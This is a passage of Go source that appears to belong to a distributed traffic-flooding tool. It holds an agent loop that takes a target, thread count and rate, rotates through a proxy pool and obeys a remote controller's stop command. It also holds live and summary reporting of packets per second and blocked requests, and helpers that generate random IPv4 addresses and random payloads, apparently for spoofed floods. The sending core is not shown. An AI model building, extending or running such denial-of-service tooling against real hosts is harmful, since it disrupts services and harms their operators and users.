		cfg.Mode, cfg.Target, cfg.Threads, cfg.Rate)

	pool := newProxyPool(cfg.Proxies)
	st := newStats()

	done := make(chan struct{})
	go func() {
		defer close(done)
		if err := run(ctx, &cfg, st, pool); err != nil {
			fmt.Fprintln(os.Stderr, "agent run:", err)
		}
	}()

	go func() {
		d := json.NewDecoder(conn)
		for {
			var m map[string]string
			if err := d.Decode(&m); err != nil {
				cancel()
				return
			}
			if m["cmd"] == "stop" {
				cancel()
				return
			}
		}
	}()

	enc := json.NewEncoder(conn)
	tick := time.NewTicker(time.Second)
	defer tick.Stop()
	var last report
	send := func(cur report) {
		enc.Encode(report{
			Pkts: cur.Pkts - last.Pkts, Bytes: cur.Bytes - last.Bytes,
			Errs: cur.Errs - last.Errs, OK: cur.OK - last.OK,
			Fail: cur.Fail - last.Fail, Blocked: cur.Blocked - last.Blocked,
			HS: cur.HS - last.HS,
		})
		last = cur
	}
	for {
		select {
		case <-done:
			send(st.report())
			return nil
		case <-tick.C:
			send(st.report())
		}
	}
}

// ---------- reporting ----------

func live(ctx context.Context, st *stats, agentCount func() int) {
	t := time.NewTicker(time.Second)
	defer t.Stop()
	var lp, lb uint64
	for {
		select {
		case <-ctx.Done():
			return
		case <-t.C:
			p, b := st.pkts.Load(), st.bytes.Load()
			_, p95, _ := st.percentiles()
			line := fmt.Sprintf("\r%d pkt/s  %s/s  ok=%d blocked=%d fail=%d err=%d p95=%s  %s   ",
				p-lp, humanBytes(b-lb), st.ok.Load(), st.blocked.Load(), st.fail.Load(),
				st.errs.Load(), p95.Round(time.Microsecond), st.codesString())
			if agentCount != nil {
				line = fmt.Sprintf("%s agents=%d", line, agentCount())
			}
			fmt.Print(line)
			lp, lb = p, b
		}
	}
}

func summary(st *stats, elapsed time.Duration) {
	p50, p95, p99 := st.percentiles()
	fmt.Print("\n--- summary ---\n")
	fmt.Printf("duration : %s\n", elapsed.Round(time.Millisecond))
	fmt.Printf("packets  : %d (%s)\n", st.pkts.Load(), humanBytes(st.bytes.Load()))
	fmt.Printf("avg pps  : %d\n", rate(st.pkts.Load(), elapsed))
	fmt.Printf("ok / fail: %d / %d\n", st.ok.Load(), st.fail.Load())
	fmt.Printf("blocked  : %d\n", st.blocked.Load())
	fmt.Printf("errors   : %d\n", st.errs.Load())
	if st.hs.Load() > 0 {
		fmt.Printf("handshake: %d\n", st.hs.Load())
	}
	if p50 > 0 {
		fmt.Printf("latency  : p50=%s p95=%s p99=%s\n",
			p50.Round(time.Microsecond), p95.Round(time.Microsecond), p99.Round(time.Microsecond))
	} else {
		fmt.Printf("latency  : n/a (fire-and-forget)\n")
	}
	if c := st.codesString(); c != "" {
		fmt.Printf("codes    : %s\n", c)
	}
}

// ---------- helpers ----------

func readLines(path string) ([]string, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer f.Close()
	var out []string
	sc := bufio.NewScanner(f)
	sc.Buffer(make([]byte, 0, 64*1024), 1024*1024)
	for sc.Scan() {
		out = append(out, sc.Text())
	}
	return out, sc.Err()
}

func newRand() *mrand.Rand {
	var s int64
	binary.Read(rand.Reader, binary.LittleEndian, &s)
	return mrand.New(mrand.NewSource(s))
}

func payload(n int, seed int64) []byte {
	b := make([]byte, n)
	mrand.New(mrand.NewSource(seed)).Read(b)
	return b
}

func randStr(r *mrand.Rand, n int) string {
	const cs = "abcdefghijklmnopqrstuvwxyz0123456789"
	out := make([]byte, n)
	for i := range out {
		out[i] = cs[r.Intn(len(cs))]
	}
	return string(out)
}

func randomIP(r *mrand.Rand) net.IP {
	for {
		a := r.Intn(223) + 1
		if a == 127 {
			continue
		}
		return net.IPv4(byte(a), byte(r.Intn(256)), byte(r.Intn(256)), byte(r.Intn(256)))
	}
}

func resolveIP(host string) (net.IP, error) {
	addrs, err := net.LookupIP(host)
	if err != nil {
		return nil, err
	}
	for _, a := range addrs {
		if v4 := a.To4(); v4 != nil {
			return v4, nil
		}
	}
	return nil, fmt.Errorf("no IPv4 address for %s", host)
}

func localIP(dst net.IP) net.IP {
	c, err := net.DialUDP("udp", nil, &net.UDPAddr{IP: dst, Port: 9})
	if err != nil {
		return nil
	}
	defer c.Close()
	return c.LocalAddr().(*net.UDPAddr).IP.To4()
}

func splitHostPort(s string) (string, int) {
	host, portStr, err := net.SplitHostPort(s)
	if err != nil {
		return s, 80
	}
	p := 80
	fmt.Sscanf(portStr, "%d", &p)
	return host, p
}

func humanBytes(b uint64) string {
	switch {
	case b >= 1<<30:
		return fmt.Sprintf("%.1f GB", float64(b)/(1<<30))
	case b >= 1<<20:
		return fmt.Sprintf("%.1f MB", float64(b)/(1<<20))
	case b >= 1<<10:
		return fmt.Sprintf("%.1f KB", float64(b)/(1<<10))
	}
	return fmt.Sprintf("%d B", b)
}

func rate(p uint64, d time.Duration) uint64 {
	if d <= 0 {
		return 0
	}
	return uint64(float64(p) / d.Seconds())
}

func fatal(err error) {
	if err != nil {
		fmt.Fprintln(os.Stderr, "error:", err)
		os.Exit(1)
	}
}